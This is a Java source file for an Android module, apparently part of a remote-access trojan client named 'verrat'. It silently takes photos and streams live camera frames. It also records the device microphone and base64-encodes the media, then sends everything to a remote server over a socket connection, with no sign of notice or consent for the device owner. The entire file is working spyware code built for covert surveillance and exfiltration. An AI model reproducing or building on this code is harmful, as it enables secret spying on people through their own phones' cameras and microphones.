package com.verrat.client.modules;

import android.content.Context;
import android.graphics.ImageFormat;
import android.hardware.camera2.*;
import android.media.Image;
import android.media.ImageReader;
import android.media.MediaRecorder;
import android.os.Handler;
import android.os.HandlerThread;
import android.util.Base64;
import android.util.Log;
import android.view.Surface;
import androidx.annotation.NonNull;
import com.verrat.client.utils.SocketClient;
import org.json.JSONObject;

import java.io.File;
import java.io.FileInputStream;
import java.nio.ByteBuffer;
import java.util.Arrays;
import java.util.concurrent.atomic.AtomicBoolean;

public class CameraModule {
    private static final String TAG = "CameraModule";
    private final Context ctx;

    private CameraDevice      openCamera;
    private ImageReader       imageReader;
    private HandlerThread     bgThread;
    private Handler           bgHandler;
    private final AtomicBoolean streaming  = new AtomicBoolean(false);
    private final AtomicBoolean threadRunning = new AtomicBoolean(false);
    private MediaRecorder     recorder;

    public CameraModule(Context ctx) { this.ctx = ctx; }

    /** Capture a single JPEG photo and send it as a file payload. */
    public void capturePhoto(String facing, SocketClient socket) {
        startBackgroundThread();
        CameraManager mgr = (CameraManager)
            ctx.getSystemService(Context.CAMERA_SERVICE);
        try {
            String cameraId = findCamera(mgr, facing);
            if (cameraId == null) return;

            imageReader = ImageReader.newInstance(1280, 720, ImageFormat.JPEG, 1);
            imageReader.setOnImageAvailableListener(reader -> {
                try (Image image = reader.acquireLatestImage()) {
                    if (image == null) return;
                    ByteBuffer buf  = image.getPlanes()[0].getBuffer();
                    byte[]     data = new byte[buf.remaining()];
                    buf.get(data);
                    String b64 = Base64.encodeToString(data, Base64.NO_WRAP);
                    JSONObject payload = new JSONObject();
                    payload.put("name", "photo_" + System.currentTimeMillis() + ".jpg");
                    payload.put("data", b64);
                    payload.put("mime", "image/jpeg");
                    socket.emitData("file", payload);
                } catch (Exception e) { Log.e(TAG, "image listener: " + e.getMessage()); }
            }, bgHandler);

            mgr.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override public void onOpened(@NonNull CameraDevice cam) {
                    openCamera = cam;
                    try {
                        CaptureRequest.Builder req =
                            cam.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                        req.addTarget(imageReader.getSurface());
                        cam.createCaptureSession(
                            Arrays.asList(imageReader.getSurface()),
                            new CameraCaptureSession.StateCallback() {
                                @Override public void onConfigured(
                                        @NonNull CameraCaptureSession s) {
                                    try {
                                        s.capture(req.build(), null, bgHandler);
                                    } catch (Exception e) {
                                        Log.e(TAG, "capture: " + e.getMessage());
                                    }
                                }
                                @Override public void onConfigureFailed(
                                        @NonNull CameraCaptureSession s) {}
                            }, bgHandler);
                    } catch (Exception e) {
                        Log.e(TAG, "onOpened: " + e.getMessage());
                    }
                }
                @Override public void onDisconnected(@NonNull CameraDevice cam) { cam.close(); }
                @Override public void onError(@NonNull CameraDevice cam, int error) { cam.close(); }
            }, bgHandler);
        } catch (Exception e) {
            Log.e(TAG, "capturePhoto: " + e.getMessage());
        }
    }

    /** Continuous JPEG frame stream over SocketIO. */
    public void startStream(String facing, SocketClient socket) {
        streaming.set(true);
        startBackgroundThread();
        CameraManager mgr = (CameraManager)
            ctx.getSystemService(Context.CAMERA_SERVICE);
        try {
            String cameraId = findCamera(mgr, facing);
            if (cameraId == null) return;

            imageReader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 2);
            imageReader.setOnImageAvailableListener(reader -> {
                if (!streaming.get()) return;
                try (Image image = reader.acquireLatestImage()) {
                    if (image == null) return;
                    ByteBuffer buf  = image.getPlanes()[0].getBuffer();
                    byte[]     data = new byte[buf.remaining()];
                    buf.get(data);
                    String b64 = Base64.encodeToString(data, Base64.NO_WRAP);
                    socket.emitFrame("camera_frame", b64);
                } catch (Exception e) { /* skip frame */ }
            }, bgHandler);

            mgr.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override public void onOpened(@NonNull CameraDevice cam) {
                    openCamera = cam;
                    try {
                        CaptureRequest.Builder req =
                            cam.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW);
                        req.addTarget(imageReader.getSurface());
                        cam.createCaptureSession(
                            Arrays.asList(imageReader.getSurface()),
                            new CameraCaptureSession.StateCallback() {
                                @Override public void onConfigured(
                                        @NonNull CameraCaptureSession s) {
                                    try {
                                        s.setRepeatingRequest(req.build(), null, bgHandler);
                                    } catch (Exception e) {
                                        Log.e(TAG, "setRepeating: " + e.getMessage());
                                    }
                                }
                                @Override public void onConfigureFailed(
                                        @NonNull CameraCaptureSession s) {}
                            }, bgHandler);
                    } catch (Exception e) {
                        Log.e(TAG, "stream onOpened: " + e.getMessage());
                    }
                }
                @Override public void onDisconnected(@NonNull CameraDevice cam) { cam.close(); }
                @Override public void onError(@NonNull CameraDevice cam, int err) { cam.close(); }
            }, bgHandler);
        } catch (Exception e) {
            Log.e(TAG, "startStream: " + e.getMessage());
        }
    }

    public void stopStream() {
        streaming.set(false);
        if (openCamera != null) { openCamera.close(); openCamera = null; }
        stopBackgroundThread();
    }

    /** Record microphone for `duration` seconds, send as file. */
    public void recordMic(int durationSec, SocketClient socket) {
        new Thread(() -> {
            try {
                File out = new File(
                    ctx.getCacheDir(), "mic_" + System.currentTimeMillis() + ".m4a");
                recorder = new MediaRecorder();
                recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
                recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
                recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
                recorder.setOutputFile(out.getAbsolutePath());
                recorder.prepare();
                recorder.start();
                Thread.sleep(durationSec * 1000L);
                recorder.stop();
                recorder.release();
                recorder = null;

                byte[] data = new byte[(int) out.length()];
                try (FileInputStream fis = new FileInputStream(out)) {
                    int offset = 0;
                    int read;
                    while (offset < data.length &&
                           (read = fis.read(data, offset, data.length - offset)) != -1) {
                        offset += read;
                    }
                }
                String b64 = Base64.encodeToString(data, Base64.NO_WRAP);
                JSONObject payload = new JSONObject();
                payload.put("name", out.getName());
                payload.put("data", b64);
                payload.put("mime", "audio/mp4");
                socket.emitData("file", payload);
                out.delete();
            } catch (Exception e) {
                Log.e(TAG, "recordMic: " + e.getMessage());
            }
        }).start();
    }

    private String findCamera(CameraManager mgr, String facing)
            throws CameraAccessException {
        int targetFacing = "front".equals(facing)
            ? CameraCharacteristics.LENS_FACING_FRONT
            : CameraCharacteristics.LENS_FACING_BACK;
        for (String id : mgr.getCameraIdList()) {
            CameraCharacteristics chars = mgr.getCameraCharacteristics(id);
            Integer f = chars.get(CameraCharacteristics.LENS_FACING);
            if (f != null && f == targetFacing) return id;
        }
        // fallback to first available camera
        return mgr.getCameraIdList().length > 0 ? mgr.getCameraIdList()[0] : null;
    }

    /**
     * Start background handler thread only if not already running.
     * Guards against double-start when capturePhoto and startStream
     * are called in quick succession.
     */
    private void startBackgroundThread() {
        if (threadRunning.compareAndSet(false, true)) {
            bgThread = new HandlerThread("CameraBackground");
            bgThread.start();
            bgHandler = new Handler(bgThread.getLooper());
        }
    }

    private void stopBackgroundThread() {
        if (threadRunning.compareAndSet(true, false)) {
            if (bgThread != null) {
                bgThread.quitSafely();
                try { bgThread.join(); } catch (InterruptedException ignored) {}
                bgThread  = null;
                bgHandler = null;
            }
        }
    }
}
